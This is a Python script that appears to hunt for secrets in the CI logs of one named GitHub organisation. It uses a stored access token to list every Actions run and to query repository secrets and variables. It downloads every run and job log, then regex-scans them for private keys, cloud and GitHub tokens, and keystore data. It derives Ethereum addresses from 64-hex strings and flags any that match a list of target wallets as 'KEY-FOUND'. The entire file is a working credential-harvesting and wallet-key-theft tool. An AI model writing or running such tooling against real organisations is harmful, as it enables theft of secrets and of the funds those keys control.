#!/usr/bin/env python3
"""Intent 140459: enumerate ALL artex-io public Actions runs (all 55 across the 15
public repos) and fetch every run log + per-job log from a GitHub-hosted runner
using the fortunaforever007 PAT, follow the 302 to
results-receiver.actions.githubusercontent.com, unzip, scan for key material,
derive EVM addresses for any 32-byte key, write results-140459/ci_logs/."""
import hashlib
import io
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from datetime import datetime, timezone

PAT = os.environ.get("GH_PAT", "").strip()

RUNS = []
RUN_META = {}
ORG_REPOS = ["traefik", "external-dns", "quickfix", "quickfix-go",
             "amazon-eks-ami", "quickfixn", "quickfix-go-examples", "yage",
             "kustomize-controller", "go-yaml-age", "quickfixn-old", "go-yaml",
             "order-gatling", "actions-checkout", "ghaction-github-runtime"]
REPOS = ["quickfix-go", "traefik", "quickfix", "amazon-eks-ami", "external-dns"]

CANDIDATES = [
    "0xf39fd6e51aad88f6f4ce6ab8827279cfffb92266",
    "0x3c44cdddb6a900fa2b585dd299e03d12fa4293bc",
    "0x90f79bf6eb2c4f870365e785982e1f101e93b906",
    "0x067abc270c4638869cd347530be34cbdd93d0ea1",
    "0xfbce3ca18556301f60de387f706787527afc23a4",
    "0x5f9f8420fc91e604e68c47c36db92cbd34b7c552",
    "0xfc46da4cbabdca9f903863de571e03a39d9079ad",
    "0x5a6472782a098230e04a891a78beee1b7d48e90c",
    "0xe361d104d6e5d19f9f3253ac765311cea199ac9b",
    "0xd9a9eb6796e81b8692392f2d93d86ffcb93521b0",
    "0x5bbcfb1ea0a3ae3d73e42420d002c11c91bd4f69",
    "0x5ea72db73825b6c151c2ff7129509c40dcc4ec02",
    "0x6c1ce305fa051a00ee873a2aeeb7448eb0f36dab",
    "0xacedf5fe5d30d440e2c07dce089ccedefce62d9a",
    "0xea1e59a531e387ed989a8277cf96b485a072c9b5",
    "0x1f65f23185bbcf0dc8299d2953c6dc7e46796683",
    "0x7017ff53e5ce4f75168becc30f36fdeed0ebe74d",
]
CANDIDATE_SET = set(CANDIDATES)

OUT = "results-140459/ci_logs"
ZIPS = os.path.join(OUT, "zips")
LOGS = os.path.join(OUT, "logs")

# ---------------------------------------------------------------------------
# Keccak-256 (original Keccak padding, not SHA3-256) + secp256k1 address
# ---------------------------------------------------------------------------
RC = [0x0000000000000001, 0x0000000000008082, 0x800000000000808A, 0x8000000080008000,
      0x000000000000808B, 0x0000000080000001, 0x8000000080008081, 0x8000000000008009,
      0x000000000000008A, 0x0000000000000088, 0x0000000080008009, 0x000000008000000A,
      0x000000008000808B, 0x800000000000008B, 0x8000000000008089, 0x8000000000008003,
      0x8000000000008002, 0x8000000000000080, 0x000000000000800A, 0x800000008000000A,
      0x8000000080008081, 0x8000000000008080, 0x0000000080000001, 0x8000000080008008]
ROT = [[0, 36, 3, 41, 18], [1, 44, 10, 45, 2], [62, 6, 43, 15, 61],
       [28, 55, 25, 21, 56], [27, 20, 39, 8, 14]]
MASK = 0xFFFFFFFFFFFFFFFF


def _rol(x, n):
    if n == 0:
        return x
    return ((x << n) | (x >> (64 - n))) & MASK


def _keccak_f(s):
    for rnd in range(24):
        C = [s[x] ^ s[x + 5] ^ s[x + 10] ^ s[x + 15] ^ s[x + 20] for x in range(5)]
        D = [C[(x - 1) % 5] ^ _rol(C[(x + 1) % 5], 1) for x in range(5)]
        for x in range(5):
            for y in range(5):
                s[x + 5 * y] ^= D[x]
        B = [0] * 25
        for x in range(5):
            for y in range(5):
                B[y + 5 * ((2 * x + 3 * y) % 5)] = _rol(s[x + 5 * y], ROT[x][y])
        for x in range(5):
            for y in range(5):
                s[x + 5 * y] = B[x + 5 * y] ^ ((~B[(x + 1) % 5 + 5 * y]) & B[(x + 2) % 5 + 5 * y])
        s[0] ^= RC[rnd]
    return s


def keccak256(data):
    rate = 136
    d = bytearray(data)
    d.append(0x01)
    while len(d) % rate:
        d.append(0)
    d[-1] |= 0x80
    s = [0] * 25
    for off in range(0, len(d), rate):
        blk = d[off:off + rate]
        for i in range(rate // 8):
            s[i] ^= int.from_bytes(blk[i * 8:i * 8 + 8], "little")
        _keccak_f(s)
    return b"".join(s[i].to_bytes(8, "little") for i in range(4))[:32]


SECP_P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
SECP_GX = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
SECP_GY = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
SECP_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141


def _ec_add(p, q):
    if p is None:
        return q
    if q is None:
        return p
    x1, y1 = p
    x2, y2 = q
    if x1 == x2 and (y1 + y2) % SECP_P == 0:
        return None
    if p == q:
        lam = (3 * x1 * x1) * pow(2 * y1, SECP_P - 2, SECP_P) % SECP_P
    else:
        lam = (y2 - y1) * pow((x2 - x1) % SECP_P, SECP_P - 2, SECP_P) % SECP_P
    x3 = (lam * lam - x1 - x2) % SECP_P
    y3 = (lam * (x1 - x3) - y1) % SECP_P
    return (x3, y3)


def _ec_mul(k, p=(SECP_GX, SECP_GY)):
    r = None
    while k:
        if k & 1:
            r = _ec_add(r, p)
        p = _ec_add(p, p)
        k >>= 1
    return r


def addr_from_priv(hexkey):
    """EVM address = last 20 bytes of keccak256(uncompressed_pubkey[1:])."""
    h = hexkey[2:] if hexkey.lower().startswith("0x") else hexkey
    if len(h) != 64:
        return None
    try:
        k = int(h, 16)
        if k <= 0 or k >= SECP_N:
            return None
        x, y = _ec_mul(k)
        pub = x.to_bytes(32, "big") + y.to_bytes(32, "big")
        return "0x" + keccak256(pub)[-20:].hex()
    except Exception:
        return None


# ---------------------------------------------------------------------------
# HTTP helpers (manual redirect handling so both hops are recorded)
# ---------------------------------------------------------------------------
class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http(url, auth=False, follow=True, timeout=90):
    headers = {"User-Agent": "ci-logs-probe-140459", "Accept": "application/vnd.github+json"}
    if auth and PAT:
        headers["Authorization"] = "Bearer " + PAT
    req = urllib.request.Request(url, headers=headers)
    opener = urllib.request.build_opener() if follow else urllib.request.build_opener(NoRedirect)
    t0 = time.time()
    try:
        with opener.open(req, timeout=timeout) as r:
            body = r.read()
            return {"status": r.status, "headers": {k.lower(): v for k, v in r.headers.items()},
                    "body": body, "ms": int((time.time() - t0) * 1000)}
    except urllib.error.HTTPError as e:
        body = b""
        try:
            body = e.read()
        except Exception:
            pass
        return {"status": e.code, "headers": {k.lower(): v for k, v in (e.headers or {}).items()},
                "body": body, "ms": int((time.time() - t0) * 1000)}
    except Exception as e:
        return {"status": None, "headers": {}, "body": b"", "error": repr(e)[:300],
                "ms": int((time.time() - t0) * 1000)}


def download_log_zip(api_url, tag):
    rec = {"tag": tag, "api_url": api_url, "first_status": None, "location": None,
           "redirect_host": None, "final_status": None, "bytes": 0, "error": None,
           "zip_path": None, "files": []}
    r1 = http(api_url, auth=True, follow=False, timeout=90)
    rec["first_status"] = r1.get("status")
    body = None
    if r1.get("status") in (301, 302, 303, 307, 308):
        loc = r1["headers"].get("location")
        rec["location"] = loc
        if loc:
            rec["redirect_host"] = urllib.parse.urlparse(loc).hostname
            r2 = http(loc, auth=False, follow=True, timeout=180)
            rec["final_status"] = r2.get("status")
            rec["bytes"] = len(r2.get("body") or b"")
            if r2.get("status") == 200 and (r2.get("body") or b"")[:2] == b"PK":
                body = r2["body"]
            else:
                rec["error"] = (r2.get("body") or b"")[:500].decode("utf-8", "replace")
                if r2.get("error"):
                    rec["error"] = (rec["error"] + " " + r2["error"])[:500]
    elif r1.get("status") == 200:
        rec["final_status"] = 200
        body = r1.get("body") or b""
        rec["bytes"] = len(body)
        if body[:2] != b"PK":
            rec["error"] = body[:500].decode("utf-8", "replace")
            body = None
    else:
        rec["error"] = (r1.get("body") or b"")[:500].decode("utf-8", "replace")
        if r1.get("error"):
            rec["error"] = (rec["error"] + " " + r1["error"])[:500]
    if body is None:
        return rec, None
    os.makedirs(ZIPS, exist_ok=True)
    zpath = os.path.join(ZIPS, tag + ".zip")
    with open(zpath, "wb") as f:
        f.write(body)
    rec["zip_path"] = zpath
    rec["sha256"] = hashlib.sha256(body).hexdigest()
    dest = os.path.join(LOGS, tag)
    os.makedirs(dest, exist_ok=True)
    try:
        with zipfile.ZipFile(io.BytesIO(body)) as z:
            for idx, info in enumerate(z.infolist()):
                if info.is_dir():
                    continue
                name = info.filename.replace("\\", "/")
                safe = name.lstrip("/").replace("..", "_")
                if not safe:
                    safe = "member_%d" % idx
                p = os.path.join(dest, safe)
                os.makedirs(os.path.dirname(p), exist_ok=True)
                data = z.read(info)
                with open(p, "wb") as f:
                    f.write(data)
                rec["files"].append({"name": name, "bytes": len(data),
                                     "path": os.path.relpath(p, OUT)})
    except Exception as e:
        rec["error"] = "unzip: " + repr(e)[:300]
    return rec, body


# ---------------------------------------------------------------------------
# Scan patterns
# ---------------------------------------------------------------------------
RX_ORACLE = re.compile(r"ORACLE_SIGNER[A-Z0-9_]*")
RX_HEX64_0X = re.compile(r"0x[0-9a-fA-F]{64}")
RX_BARE64 = re.compile(r"(?<![0-9a-fA-Fx])[0-9a-fA-F]{64}(?![0-9a-fA-F])")
RX_ADDR40 = re.compile(r"0x[0-9a-fA-F]{40}(?![0-9a-fA-F])")
RX_AKIA = re.compile(r"AKIA[0-9A-Z]{16}")
RX_AWS_SECRET = re.compile(r"(?:AWS_SECRET_ACCESS_KEY|aws_secret_access_key)\s*[:=]\s*[\"']?([A-Za-z0-9/+=]{20,})")
RX_GH = re.compile(r"(?:gh[pousr]_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{20,})")
RX_TSKEY = re.compile(r"tskey-[A-Za-z0-9_-]{10,}")
RX_OPS = re.compile(r"ops_[A-Za-z0-9_-]{10,}")
RX_OPREF = re.compile(r"op://[^\s\"'<>\)\]\}]+")
RX_KEYCTX = re.compile(r"(?i)(private[\s_-]?key|privkey|secret[\s_-]?key|privatekey|mnemonic|keystore|signer|wallet|oracle)")
RX_ORACLE_CTX = re.compile(r"(?i)(ORACLE_SIGNER|oracle[_-]?signer)")
RX_KEYSTORE_HINT = re.compile(r'"(crypto|ciphertext|kdf)"\s*:')

MAX_EXAMPLES = 6
MAX_TOKENS = 20000


def add_hit(store, token, source, member, line_no, line):
    e = store.get(token)
    if e is None:
        if len(store) >= MAX_TOKENS:
            return
        e = {"count": 0, "examples": []}
        store[token] = e
    e["count"] += 1
    if len(e["examples"]) < MAX_EXAMPLES:
        e["examples"].append({"source": source, "member": member,
                              "line_no": line_no, "line": line[:500]})


def scan_blob(text, source, member, hits):
    lines = text.splitlines()
    for i, line in enumerate(lines, 1):
        is_keyctx = bool(RX_KEYCTX.search(line))
        is_orctx = bool(RX_ORACLE_CTX.search(line))
        for m in RX_ORACLE.finditer(line):
            add_hit(hits["oracle"], m.group(0), source, member, i, line)
        if is_orctx and len(hits["oracle_lines"]) < 200:
            hits["oracle_lines"].append({"source": source, "member": member,
                                         "line_no": i, "line": line[:600]})
        for m in RX_HEX64_0X.finditer(line):
            tok = m.group(0).lower()
            e = hits["hex64"].get(tok)
            if e is None:
                d = addr_from_priv(tok)
                e = {"count": 0, "examples": [], "derived": d,
                     "key_context": bool(is_keyctx),
                     "candidate_match": bool(d and d.lower() in CANDIDATE_SET)}
                if len(hits["hex64"]) < MAX_TOKENS:
                    hits["hex64"][tok] = e
            e["count"] += 1
            if is_keyctx:
                e["key_context"] = True
            if len(e["examples"]) < MAX_EXAMPLES:
                e["examples"].append({"source": source, "member": member,
                                      "line_no": i, "line": line[:500],
                                      "key_context": is_keyctx})
        if is_keyctx:
            for m in RX_BARE64.finditer(line):
                tok = m.group(0).lower()
                e = hits["bare64_keyctx"].get(tok)
                if e is None:
                    d = addr_from_priv(tok)
                    e = {"count": 0, "examples": [], "derived": d,
                         "candidate_match": bool(d and d.lower() in CANDIDATE_SET)}
                    if len(hits["bare64_keyctx"]) < MAX_TOKENS:
                        hits["bare64_keyctx"][tok] = e
                e["count"] += 1
                if len(e["examples"]) < MAX_EXAMPLES:
                    e["examples"].append({"source": source, "member": member,
                                          "line_no": i, "line": line[:500]})
        for m in RX_ADDR40.finditer(line):
            tok = m.group(0).lower()
            e = hits["addr40"].get(tok)
            if e is None:
                if len(hits["addr40"]) >= MAX_TOKENS:
                    continue
                e = {"count": 0, "candidate": tok in CANDIDATE_SET,
                     "source": source, "member": member, "line_no": i, "line": line[:300]}
                hits["addr40"][tok] = e
            e["count"] += 1
        for m in RX_AKIA.finditer(line):
            add_hit(hits["akia"], m.group(0), source, member, i, line)
        for m in RX_AWS_SECRET.finditer(line):
            add_hit(hits["aws_secret_ctx"], m.group(0), source, member, i, line)
        for m in RX_GH.finditer(line):
            add_hit(hits["gh_tokens"], m.group(0), source, member, i, line)
        for m in RX_TSKEY.finditer(line):
            add_hit(hits["tskey"], m.group(0), source, member, i, line)
        for m in RX_OPS.finditer(line):
            add_hit(hits["ops"], m.group(0), source, member, i, line)
        for m in RX_OPREF.finditer(line):
            add_hit(hits["op_ref"], m.group(0), source, member, i, line)
        if RX_KEYSTORE_HINT.search(line) and len(hits["keystore_lines"]) < 300:
            hits["keystore_lines"].append({"source": source, "member": member,
                                           "line_no": i, "line": line[:800]})


def enumerate_runs():
    """List every Actions run of the 15 public artex-io repos (paginated)."""
    runs = []
    meta = {}
    for repo in ORG_REPOS:
        total = None
        for page in range(1, 11):
            u = ("https://api.github.com/repos/artex-io/%s/actions/runs?per_page=100&page=%d"
                 % (repo, page))
            r = http(u, auth=True, follow=True)
            if r.get("status") != 200:
                meta.setdefault(repo, {})["error"] = {
                    "status": r.get("status"),
                    "body": (r.get("body") or b"")[:200].decode("utf-8", "replace")}
                break
            try:
                jd = json.loads((r.get("body") or b"").decode("utf-8", "replace"))
            except Exception as e:
                meta.setdefault(repo, {})["error"] = repr(e)[:200]
                break
            total = jd.get("total_count")
            wrs = jd.get("workflow_runs") or []
            for w in wrs:
                rid = w.get("id")
                if not rid:
                    continue
                runs.append((repo, rid))
                meta["%s/%s" % (repo, rid)] = {
                    "repo": repo, "run_id": rid, "name": w.get("name"),
                    "display_title": w.get("display_title"),
                    "event": w.get("event"), "status": w.get("status"),
                    "conclusion": w.get("conclusion"),
                    "created_at": w.get("created_at"),
                    "updated_at": w.get("updated_at"),
                    "head_sha": w.get("head_sha"),
                    "head_branch": w.get("head_branch"),
                    "html_url": w.get("html_url"),
                }
            if len(wrs) < 100:
                break
            time.sleep(0.2)
        meta.setdefault(repo, {})["total_count"] = total
        time.sleep(0.15)
    return runs, meta


def main():
    os.makedirs(OUT, exist_ok=True)
    os.makedirs(ZIPS, exist_ok=True)
    os.makedirs(LOGS, exist_ok=True)
    t_start = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

    global RUNS, RUN_META
    RUNS, RUN_META = enumerate_runs()
    print("ENUMERATED runs=%d" % len(RUNS))

    result = {
        "intent": 140459,
        "generated_at": t_start,
        "pat_principal": None,
        "runs": {},
        "downloads": [],
        "actions_secrets": {},
        "actions_variables": {},
        "hits": {
            "oracle": {}, "oracle_lines": [], "hex64": {}, "bare64_keyctx": {},
            "addr40": {}, "akia": {}, "aws_secret_ctx": {}, "gh_tokens": {},
            "tskey": {}, "ops": {}, "op_ref": {}, "keystore_lines": [],
        },
        "scan_stats": {"total_files": 0, "total_bytes": 0, "blobs_scanned": 0},
        "run_meta": {},
    }
    result["run_meta"] = RUN_META

    u = http("https://api.github.com/user", auth=True, follow=True)
    if u.get("status") == 200:
        try:
            j = json.loads(u["body"].decode("utf-8", "replace"))
            result["pat_principal"] = {"login": j.get("login"), "id": j.get("id")}
        except Exception:
            pass

    for repo in REPOS:
        for kind in ("secrets", "variables"):
            url = "https://api.github.com/repos/artex-io/%s/actions/%s" % (repo, kind)
            r = http(url, auth=True, follow=True)
            body_txt = (r.get("body") or b"").decode("utf-8", "replace")
            result["actions_secrets" if kind == "secrets" else "actions_variables"][repo] = {
                "status": r.get("status"), "url": url, "body": body_txt[:4000],
            }
            time.sleep(0.2)

    for repo, rid in RUNS:
        key = "%s/%s" % (repo, rid)
        rinfo = {"repo": repo, "run_id": rid, "html_url":
                 "https://github.com/artex-io/%s/actions/runs/%s" % (repo, rid),
                 "jobs": [], "run_log": None, "job_logs": {}}
        result["runs"][key] = rinfo
        jobs_url = ("https://api.github.com/repos/artex-io/%s/actions/runs/%s/jobs?per_page=100"
                    % (repo, rid))
        jr = http(jobs_url, auth=True, follow=True)
        jtxt = (jr.get("body") or b"").decode("utf-8", "replace")
        jobs = []
        try:
            jd = json.loads(jtxt)
            jobs = jd.get("jobs") or []
            rinfo["jobs_total_count"] = jd.get("total_count")
        except Exception:
            rinfo["jobs_error"] = jtxt[:500]
        rinfo["jobs"] = [{"id": j.get("id"), "name": j.get("name"),
                          "status": j.get("status"), "conclusion": j.get("conclusion"),
                          "started_at": j.get("started_at"),
                          "completed_at": j.get("completed_at"),
                          "runner_name": j.get("runner_name"),
                          "steps": len(j.get("steps") or [])} for j in jobs]

        tag = "%s_run_%s" % (repo, rid)
        api_url = ("https://api.github.com/repos/artex-io/%s/actions/runs/%s/logs"
                   % (repo, rid))
        rec, _ = download_log_zip(api_url, tag)
        rec["kind"] = "run_log"
        rec["repo"] = repo
        rec["run_id"] = rid
        rec["url"] = rinfo["html_url"]
        rinfo["run_log"] = rec
        result["downloads"].append(rec)
        print("RUNLOG %s first=%s host=%s final=%s bytes=%s files=%d err=%s" % (
            key, rec.get("first_status"), rec.get("redirect_host"), rec.get("final_status"),
            rec.get("bytes"), len(rec.get("files") or []), (rec.get("error") or "")[:120]))
        time.sleep(0.2)

        for j in jobs:
            jid = j.get("id")
            if not jid:
                continue
            jtag = "%s_run_%s_job_%s" % (repo, rid, jid)
            jurl = ("https://api.github.com/repos/artex-io/%s/actions/jobs/%s/logs"
                    % (repo, jid))
            jrec, _ = download_log_zip(jurl, jtag)
            jrec["kind"] = "job_log"
            jrec["repo"] = repo
            jrec["run_id"] = rid
            jrec["job_id"] = jid
            jrec["job_name"] = j.get("name")
            jrec["url"] = ("https://github.com/artex-io/%s/actions/runs/%s/job/%s"
                           % (repo, rid, jid))
            rinfo["job_logs"][str(jid)] = jrec
            result["downloads"].append(jrec)
            print("JOBLOG %s job=%s final=%s bytes=%s files=%d err=%s" % (
                key, jid, jrec.get("final_status"), jrec.get("bytes"),
                len(jrec.get("files") or []), (jrec.get("error") or "")[:120]))
            time.sleep(0.15)

        with open(os.path.join(OUT, "index_140459.json"), "w") as f:
            json.dump(result, f)

    hits = result["hits"]
    for rec in result["downloads"]:
        src_url = rec.get("url")
        for f in rec.get("files") or []:
            path = os.path.join(OUT, f["path"])
            try:
                data = open(path, "rb").read()
            except Exception:
                continue
            result["scan_stats"]["total_files"] += 1
            result["scan_stats"]["total_bytes"] += len(data)
            text = data.decode("utf-8", "replace")
            scan_blob(text, src_url, f["name"], hits)
            result["scan_stats"]["blobs_scanned"] += 1

    cand_hits = []
    for store_name in ("hex64", "bare64_keyctx"):
        for tok, e in hits[store_name].items():
            if e.get("candidate_match"):
                cand_hits.append({"store": store_name, "token": tok,
                                  "derived": e.get("derived"),
                                  "examples": e["examples"][:3]})
    result["candidate_matches"] = cand_hits

    lines = []
    lines.append("INTENT 140459 ci-log key hunt summary (generated %s)" % t_start)
    lines.append("PAT principal: %s" % json.dumps(result.get("pat_principal")))
    lines.append("RUNS: %d  downloads: %d  files: %d  bytes: %d" % (
        len(result["runs"]), len(result["downloads"]),
        result["scan_stats"]["total_files"], result["scan_stats"]["total_bytes"]))
    lines.append("")
    lines.append("ENUMERATED RUNS: %d" % len(RUNS))
    lines.append("== ACTIONS SECRETS / VARIABLES (PAT) ==")
    for repo in REPOS:
        s = result["actions_secrets"].get(repo, {})
        v = result["actions_variables"].get(repo, {})
        lines.append("SECRETS %s status=%s body=%s" % (repo, s.get("status"),
                     (s.get("body") or "").replace("\n", " ")[:300]))
        lines.append("VARIABLES %s status=%s body=%s" % (repo, v.get("status"),
                     (v.get("body") or "").replace("\n", " ")[:300]))
    lines.append("")
    lines.append("== PER-RUN DOWNLOAD STATUS ==")
    for repo, rid in RUNS:
        key = "%s/%s" % (repo, rid)
        rinfo = result["runs"][key]
        rl = rinfo.get("run_log") or {}
        jobs_ok = sum(1 for jr2 in (rinfo.get("job_logs") or {}).values()
                      if jr2.get("final_status") == 200 and jr2.get("bytes", 0) > 0)
        jobs_total = len(rinfo.get("job_logs") or {})
        lines.append("RUN %s runlog[first=%s host=%s final=%s bytes=%s files=%s] jobs[ok=%d/%d]" % (
            key, rl.get("first_status"), rl.get("redirect_host"), rl.get("final_status"),
            rl.get("bytes"), len(rl.get("files") or []), jobs_ok, jobs_total))
        for jid, jr2 in (rinfo.get("job_logs") or {}).items():
            if jr2.get("final_status") != 200 or jr2.get("bytes", 0) == 0:
                lines.append("  JOBLOG-FAIL %s job=%s(%s) first=%s final=%s err=%s" % (
                    key, jid, jr2.get("job_name"), jr2.get("first_status"),
                    jr2.get("final_status"), (jr2.get("error") or "").replace("\n", " ")[:200]))
    lines.append("")
    lines.append("== HITS ==")
    lines.append("ORACLE_SIGNER tokens: %d" % len(hits["oracle"]))
    for tok, e in hits["oracle"].items():
        ex = e["examples"][0]
        lines.append("ORACLE token=%s count=%d src=%s member=%s line=%s | %s" % (
            tok, e["count"], ex["source"], ex["member"], ex["line_no"], ex["line"][:300]))
    for ol in hits["oracle_lines"][:60]:
        lines.append("ORACLE-LINE %s %s:%s | %s" % (ol["source"], ol["member"],
                                                    ol["line_no"], ol["line"][:400]))
    lines.append("")
    lines.append("0x64-HITS unique=%d" % len(hits["hex64"]))
    for tok, e in sorted(hits["hex64"].items(),
                         key=lambda kv: (not kv[1].get("key_context"), kv[0])):
        ex = e["examples"][0] if e["examples"] else {}
        lines.append("HEX64 %s derived=%s key_ctx=%s cand_match=%s count=%d src=%s member=%s line=%s | %s" % (
            tok, e.get("derived"), e.get("key_context"), e.get("candidate_match"),
            e["count"], ex.get("source"), ex.get("member"), ex.get("line_no"),
            (ex.get("line") or "")[:300]))
    lines.append("BARE64-KEYCTX unique=%d" % len(hits["bare64_keyctx"]))
    for tok, e in hits["bare64_keyctx"].items():
        ex = e["examples"][0] if e["examples"] else {}
        lines.append("BARE64 %s derived=%s cand_match=%s count=%d src=%s member=%s line=%s | %s" % (
            tok, e.get("derived"), e.get("candidate_match"), e["count"],
            ex.get("source"), ex.get("member"), ex.get("line_no"),
            (ex.get("line") or "")[:300]))
    lines.append("")
    lines.append("AKIA: %s" % json.dumps(hits["akia"])[:2000])
    lines.append("AWS_SECRET_CTX: %s" % json.dumps(hits["aws_secret_ctx"])[:2000])
    lines.append("GH_TOKENS: %s" % json.dumps(hits["gh_tokens"])[:2000])
    lines.append("TSKEY: %s" % json.dumps(hits["tskey"])[:1000])
    lines.append("OPS_: %s" % json.dumps(hits["ops"])[:1000])
    lines.append("OP_REF: %s" % json.dumps(hits["op_ref"])[:2000])
    lines.append("KEYSTORE_LINES: %d" % len(hits["keystore_lines"]))
    for kl in hits["keystore_lines"][:40]:
        lines.append("KEYSTORE-LINE %s %s:%s | %s" % (kl["source"], kl["member"],
                                                      kl["line_no"], kl["line"][:400]))
    lines.append("")
    lines.append("ADDR40 unique=%d" % len(hits["addr40"]))
    cand40 = [a for a, e in hits["addr40"].items() if e.get("candidate")]
    lines.append("ADDR40 candidate_matches=%s" % json.dumps(cand40))
    lines.append("ADDR40_ALL: %s" % ",".join(sorted(hits["addr40"].keys())))
    lines.append("")
    lines.append("CANDIDATE_MATCHES: %s" % json.dumps(result.get("candidate_matches"))[:2000])
    lines.append("")
    for store_name in ("hex64", "bare64_keyctx"):
        for tok, e in hits[store_name].items():
            if store_name == "hex64" and not e.get("key_context"):
                continue
            ex = e["examples"][0] if e["examples"] else {}
            lines.append("KEY-FOUND | %s | SOURCE=%s#member=%s | DERIVED=%s" % (
                tok, ex.get("source"), ex.get("member"), e.get("derived")))
    for name, store in (("AKIA", hits["akia"]), ("GH_TOKEN", hits["gh_tokens"]),
                        ("TSKEY", hits["tskey"]), ("OPS", hits["ops"]),
                        ("OP_REF", hits["op_ref"])):
        for tok, e in store.items():
            ex = e["examples"][0] if e["examples"] else {}
            lines.append("KEY-FOUND | %s | SOURCE=%s#member=%s | DERIVED=n/a" % (
                tok, ex.get("source"), ex.get("member")))
    lines.append("")
    lines.append("SCAN_STATS: %s" % json.dumps(result["scan_stats"]))

    with open(os.path.join(OUT, "summary-140459.txt"), "w") as f:
        f.write("\n".join(lines) + "\n")
    with open(os.path.join(OUT, "scan_140459.json"), "w") as f:
        json.dump({
            "intent": 140459, "generated_at": t_start,
            "pat_principal": result.get("pat_principal"),
            "actions_secrets": result["actions_secrets"],
            "actions_variables": result["actions_variables"],
            "runs_status": {k: {
                "repo": v["repo"], "run_id": v["run_id"], "html_url": v["html_url"],
                "jobs_total_count": v.get("jobs_total_count"),
                "run_log": {kk: vv for kk, vv in (v.get("run_log") or {}).items()
                            if kk != "files"},
                "run_log_files": [f["name"] for f in (v.get("run_log") or {}).get("files", [])],
                "job_logs": {jid: {kk: vv for kk, vv in jr2.items() if kk != "files"}
                             for jid, jr2 in (v.get("job_logs") or {}).items()},
            } for k, v in result["runs"].items()},
            "run_meta": result.get("run_meta"),
            "hits": hits,
            "candidate_matches": result.get("candidate_matches"),
            "scan_stats": result["scan_stats"],
        }, f)
    with open(os.path.join(OUT, "index_140459.json"), "w") as f:
        json.dump(result, f)
    print("DONE intent 140459")


if __name__ == "__main__":
    main()
